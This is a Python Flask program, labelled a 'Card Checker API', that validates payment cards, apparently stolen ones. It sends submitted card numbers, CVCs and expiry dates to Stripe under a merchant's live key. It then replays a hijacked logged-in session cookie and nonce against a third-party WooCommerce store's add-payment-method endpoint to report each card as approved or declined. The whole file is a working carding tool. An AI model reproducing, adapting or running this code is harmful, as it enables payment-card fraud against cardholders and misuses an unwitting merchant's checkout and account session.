#!/usr/bin/env python3
# Card Checker API by Colin

from flask import Flask, request, jsonify
import requests
import re
import json
import time

app = Flask(__name__)

@app.route('/')
def home():
    return jsonify({
        "status": "active",
        "endpoints": {
            "/check": "POST - Check a card (send JSON with card details)",
            "/bin/<bin_number>": "GET - Check BIN information",
            "/status": "GET - API status"
        },
        "usage": "Send POST to /check with: number, exp_month, exp_year, cvc, postal_code, country"
    })

@app.route('/status')
def status():
    return jsonify({"status": "online", "timestamp": int(time.time())})

@app.route('/bin/<bin_number>')
def bin_check(bin_number):
    """Check BIN information like binlist.net"""
    try:
        url = f"https://lookup.binlist.net/{bin_number}"
        headers = {'Accept': 'application/json'}
        response = requests.get(url, headers=headers, timeout=5)
        
        if response.status_code == 200:
            data = response.json()
            return jsonify({
                "success": True,
                "bin": bin_number,
                "scheme": data.get('scheme', 'Unknown'),
                "type": data.get('type', 'Unknown'),
                "brand": data.get('brand', 'Unknown'),
                "bank": data.get('bank', {}).get('name', 'Unknown'),
                "country": data.get('country', {}).get('name', 'Unknown'),
                "emoji": data.get('country', {}).get('emoji', '')
            })
        else:
            return jsonify({"success": False, "error": "BIN not found"}), 404
    except Exception as e:
        return jsonify({"success": False, "error": str(e)}), 500

@app.route('/check', methods=['POST'])
def check_card():
    """Check card using Stripe API method"""
    try:
        # Get card data from JSON
        data = request.get_json()
        
        if not data:
            return jsonify({"success": False, "error": "No JSON data provided"}), 400
        
        # Required fields
        required = ['number', 'exp_month', 'exp_year', 'cvc', 'postal_code', 'country']
        for field in required:
            if field not in data:
                return jsonify({"success": False, "error": f"Missing field: {field}"}), 400
        
        # Clean card number
        card_number = data['number'].replace(' ', '').replace('-', '')
        bin_number = card_number[:6]
        
        # Step 1: Get Stripe payment method token
        stripe_headers = {
            'accept': 'application/json',
            'accept-language': 'en-IN',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://js.stripe.com',
            'priority': 'u=1, i',
            'referer': 'https://js.stripe.com/',
            'sec-ch-ua': '"Chromium";v="127", "Not)A;Brand";v="99", "Microsoft Edge Simulate";v="127", "Lemur";v="127"',
            'sec-ch-ua-mobile': '?1',
            'sec-ch-ua-platform': '"Android"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-site',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Mobile Safari/537.36',
        }
        
        # Build Stripe data
        stripe_data = f"""type=card&card[number]={card_number}&card[cvc]={data['cvc']}&"""
        stripe_data += f"""card[exp_year]={data['exp_year']}&card[exp_month]={data['exp_month']}&"""
        stripe_data += f"""allow_redisplay=unspecified&billing_details[address][postal_code]={data['postal_code']}&"""
        stripe_data += f"""billing_details[address][country]={data['country']}&"""
        stripe_data += """payment_user_agent=stripe.js%2Feeaff566a9%3B+stripe-js-v3%2Feeaff566a9%3B+payment-element%3B+deferred-intent&"""
        stripe_data += """referrer=https%3A%2F%2Fsissylover.com&time_on_page=106257&"""
        stripe_data += """client_attribution_metadata[client_session_id]=7510b51f-874a-4656-995e-7fbae42decf0&"""
        stripe_data += """client_attribution_metadata[merchant_integration_source]=elements&"""
        stripe_data += """client_attribution_metadata[merchant_integration_subtype]=payment-element&"""
        stripe_data += """client_attribution_metadata[merchant_integration_version]=2021&"""
        stripe_data += """client_attribution_metadata[payment_intent_creation_flow]=deferred&"""
        stripe_data += """client_attribution_metadata[payment_method_selection_flow]=merchant_specified&"""
        stripe_data += """client_attribution_metadata[elements_session_config_id]=215c9d32-a7cd-4a8c-93cf-7f7b29a59cf5&"""
        stripe_data += """client_attribution_metadata[merchant_integration_additional_elements][0]=payment&"""
        stripe_data += """guid=b2514c73-0069-4889-8279-91478f3c8830579aa0&muid=f78687fd-ff9d-4786-8a90-e849557a1c0d8d47e6&"""
        stripe_data += """sid=91e26133-ee48-42dd-bd10-3a267649d3263db061&"""
        stripe_data += """key=pk_live_518G6HgBRoi4Zakzj7hzizB84DJGzRPWHatOPXSic41SmKx32hRXNCGhc4jKVLOT5zAcTBc8tiJxko1hW8ofjOg0r00E2xH7YBP&_stripe_version=2024-06-20"""
        
        # Make Stripe request
        stripe_response = requests.post(
            'https://api.stripe.com/v1/payment_methods',
            headers=stripe_headers,
            data=stripe_data,
            timeout=10
        )
        
        stripe_result = stripe_response.json()
        
        # Check if payment method was created
        if 'id' in stripe_result:
            pm_id = stripe_result['id']
            
            # Step 2: Make second request to sissylover.com
            cookies = {
                '__stripe_mid': 'f78687fd-ff9d-4786-8a90-e849557a1c0d8d47e6',
                '__stripe_sid': '91e26133-ee48-42dd-bd10-3a267649d3263db061',
                'viewed_cookie_policy': 'yes',
                'cli_user_preference': 'en-cli-yes-checkbox-necessary-yes-checkbox-non-necessary-yes',
                'CookieLawInfoConsent': 'eyJ2ZXIiOiIxIiwibmVjZXNzYXJ5IjoidHJ1ZSIsIm5vbi1uZWNlc3NhcnkiOiJ0cnVlIn0=',
                'PHPSESSID': '41cc6393e0fda15324987daaf7f02bb6',
                'wordpress_logged_in_96b6c2e14a298a8aacd485caf4831926': 'username_6b1b483352%7C1777717104%7CuzDlZ6zWKucjw8ppytDNL7tqRWatPFZWVk5gg9RYerM%7C4b3fd7beacf55edff41a1098a74352944067e545680107f7318b8de49d036d6c',
            }
            
            headers2 = {
                'accept': '*/*',
                'accept-language': 'en-IN',
                'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                'origin': 'https://sissylover.com',
                'priority': 'u=1, i',
                'referer': 'https://sissylover.com/my-account/add-payment-method/',
                'sec-ch-ua': '"Chromium";v="127", "Not)A;Brand";v="99", "Microsoft Edge Simulate";v="127", "Lemur";v="127"',
                'sec-ch-ua-mobile': '?1',
                'sec-ch-ua-platform': '"Android"',
                'sec-fetch-dest': 'empty',
                'sec-fetch-mode': 'cors',
                'sec-fetch-site': 'same-origin',
                'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Mobile Safari/537.36',
                'x-requested-with': 'XMLHttpRequest',
            }
            
            params = {'wc-ajax': 'wc_stripe_create_and_confirm_setup_intent'}
            
            data2 = {
                'action': 'create_and_confirm_setup_intent',
                'wc-stripe-payment-method': pm_id,
                'wc-stripe-payment-type': 'card',
                '_ajax_nonce': '10a63a8213',
            }
            
            response2 = requests.post(
                'https://sissylover.com/',
                params=params,
                cookies=cookies,
                headers=headers2,
                data=data2,
                timeout=10
            )
            
            result2 = response2.json()
            
            # Get BIN info
            bin_info = {}
            try:
                bin_url = f"https://lookup.binlist.net/{bin_number}"
                bin_response = requests.get(bin_url, headers={'Accept': 'application/json'}, timeout=5)
                if bin_response.status_code == 200:
                    bin_data = bin_response.json()
                    bin_info = {
                        "scheme": bin_data.get('scheme', 'Unknown'),
                        "type": bin_data.get('type', 'Unknown'),
                        "brand": bin_data.get('brand', 'Unknown'),
                        "bank": bin_data.get('bank', {}).get('name', 'Unknown'),
                        "country": bin_data.get('country', {}).get('name', 'Unknown')
                    }
            except:
                pass
            
            # Determine result
            if 'error' in stripe_result:
                status = "declined"
                message = stripe_result['error'].get('message', 'Card declined')
            elif 'success' in result2 and result2['success']:
                status = "approved"
                message = "Card approved"
            else:
                status = "declined"
                message = result2.get('data', {}).get('message', 'Card declined')
            
            return jsonify({
                "success": True,
                "card": {
                    "bin": bin_number,
                    "last4": card_number[-4:],
                    "exp_month": data['exp_month'],
                    "exp_year": data['exp_year'],
                    "country": data['country']
                },
                "bin_info": bin_info,
                "result": {
                    "status": status,
                    "message": message,
                    "stripe_response": stripe_result,
                    "merchant_response": result2
                },
                "timestamp": int(time.time())
            })
            
        else:
            return jsonify({
                "success": False,
                "error": stripe_result.get('error', {}).get('message', 'Unknown error'),
                "stripe_response": stripe_result
            }), 400
            
    except Exception as e:
        return jsonify({"success": False, "error": str(e)}), 500

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=8080, debug=True)
